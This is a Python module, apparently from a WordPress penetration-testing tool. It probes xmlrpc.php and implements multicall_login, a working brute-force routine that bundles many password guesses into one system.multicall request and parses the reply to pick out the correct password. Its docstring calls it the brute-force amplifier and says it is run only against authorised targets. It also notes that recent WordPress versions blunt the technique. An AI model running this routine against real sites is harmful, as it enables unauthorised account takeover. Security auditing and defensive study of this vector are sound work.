"""XML-RPC probing and brute-force amplification via ``xmlrpc.php``.

As an *enumeration* vector XML-RPC is weak: ``wp.getUsersBlogs`` returns the same
"Incorrect username or password" fault whether or not the user exists. Its real
power is ``system.multicall``: dozens of credential checks bundled into a single
HTTP request — the canonical WordPress brute-force amplifier. This module detects
the endpoint and exposes ``multicall_login`` for the brute-force step to use.

XML from the target is parsed with the stdlib parser; the tool is only ever run
against authorised/self-hosted targets (see README ethics).
"""

from __future__ import annotations

import html
from collections.abc import Iterator
from xml.etree import ElementTree as ET

from ..http_client import HttpError, WpHttp
from ..models import User
from .base import Technique, TechniqueContext

_MULTICALL = "system.multicall"
_GET_USERS_BLOGS = "wp.getUsersBlogs"


def _listmethods_payload() -> str:
    return "<?xml version='1.0'?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>"


def xmlrpc_status(http: WpHttp) -> tuple[bool, set[str]]:
    """Return (enabled, available_methods)."""
    try:
        resp = http.post(
            "xmlrpc.php",
            data=_listmethods_payload(),
            headers={"Content-Type": "text/xml"},
        )
    except HttpError:
        return False, set()
    if resp.status_code != 200 or "<methodResponse" not in (resp.text or ""):
        return False, set()
    methods = {m.strip() for m in _iter_string_values(resp.text)}
    return True, methods


def _iter_string_values(xml_text: str) -> Iterator[str]:
    try:
        root = ET.fromstring(xml_text)
    except ET.ParseError:
        return
    for s in root.iter("string"):
        if s.text:
            yield s.text


def _multicall_payload(username: str, passwords: list[str]) -> str:
    calls = []
    for pw in passwords:
        calls.append(
            "<value><struct>"
            "<member><name>methodName</name><value><string>"
            + _GET_USERS_BLOGS
            + "</string></value></member>"
            "<member><name>params</name><value><array><data>"
            "<value><string>" + html.escape(username) + "</string></value>"
            "<value><string>" + html.escape(pw) + "</string></value>"
            "</data></array></value></member>"
            "</struct></value>"
        )
    return (
        "<?xml version='1.0'?><methodCall><methodName>" + _MULTICALL + "</methodName>"
        "<params><param><value><array><data>"
        + "".join(calls)
        + "</data></array></value></param></params>"
        "</methodCall>"
    )


def multicall_login(http: WpHttp, username: str, passwords: list[str]) -> tuple[str | None, int]:
    """Try many passwords in one request. Returns (found_password|None, attempts)."""
    if not passwords:
        return None, 0
    try:
        resp = http.post(
            "xmlrpc.php",
            data=_multicall_payload(username, passwords),
            headers={"Content-Type": "text/xml"},
        )
    except HttpError:
        return None, 0
    attempts = len(passwords)
    if resp.status_code != 200:
        return None, attempts
    try:
        root = ET.fromstring(resp.text)
    except ET.ParseError:
        return None, attempts

    # A multicall response is an array whose entries are, per call, EITHER a fault
    # struct (wrong credentials) OR a one-element array wrapping the method's return
    # value (a successful wp.getUsersBlogs). We require that success shape — a nested
    # <array> and no faultCode — so a non-multicall body (e.g. a listMethods string
    # array, or an error page) can never be misread as a cracked password.
    data = root.find("./params/param/value/array/data")
    if data is None:
        return None, attempts
    for idx, value in enumerate(data.findall("value")):
        is_fault = any((n.text or "") == "faultCode" for n in value.iter("name"))
        is_success = value.find("array") is not None and not is_fault
        if is_success and idx < len(passwords):
            return passwords[idx], attempts
    return None, attempts


class XmlrpcTechnique(Technique):
    name = "xmlrpc"

    def run(self, ctx: TechniqueContext) -> list[User]:
        report = ctx.report
        enabled, methods = xmlrpc_status(ctx.http)
        report.xmlrpc_enabled = enabled
        if not enabled:
            report.xmlrpc_multicall = False
            report.note("xmlrpc: xmlrpc.php not enabled")
            return []
        amp = _MULTICALL in methods
        report.xmlrpc_multicall = amp
        if amp:
            report.note(
                "xmlrpc: xmlrpc.php enabled with system.multicall. Note: modern WordPress "
                "aborts further auth after the first failed login in a multicall, so naive "
                "amplification is mitigated (only useful on older/unpatched targets)."
            )
        else:
            report.note("xmlrpc: xmlrpc.php enabled (no system.multicall)")
        return []  # XML-RPC does not enumerate users directly; it can amplify brute-force
